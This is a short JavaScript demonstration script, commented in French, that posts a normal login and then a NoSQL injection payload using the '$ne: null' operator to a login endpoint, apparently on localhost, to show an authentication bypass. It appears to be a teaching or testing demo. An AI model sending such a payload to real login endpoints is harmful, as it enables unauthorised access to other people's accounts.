// Script de démonstration (branche demo/nosql-injection uniquement).
// Envoie une requête normale puis une charge contenant l'opérateur $ne.
const base = process.env.DEMO_API_URL || 'http://localhost:3002/api/v1';

async function login(label, payload) {
  const response = await fetch(`${base}/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });
  const text = await response.text();
  console.log(`${label} -> ${response.status} ${text.slice(0, 220)}`);
}

await login('Email inconnu (chaîne normale)', {
  email: 'inconnu@test.local',
  password: 'x',
});

await login('Injection NoSQL { email: { $ne: null }, password: "x" }', {
  email: { $ne: null },
  password: 'x',
});
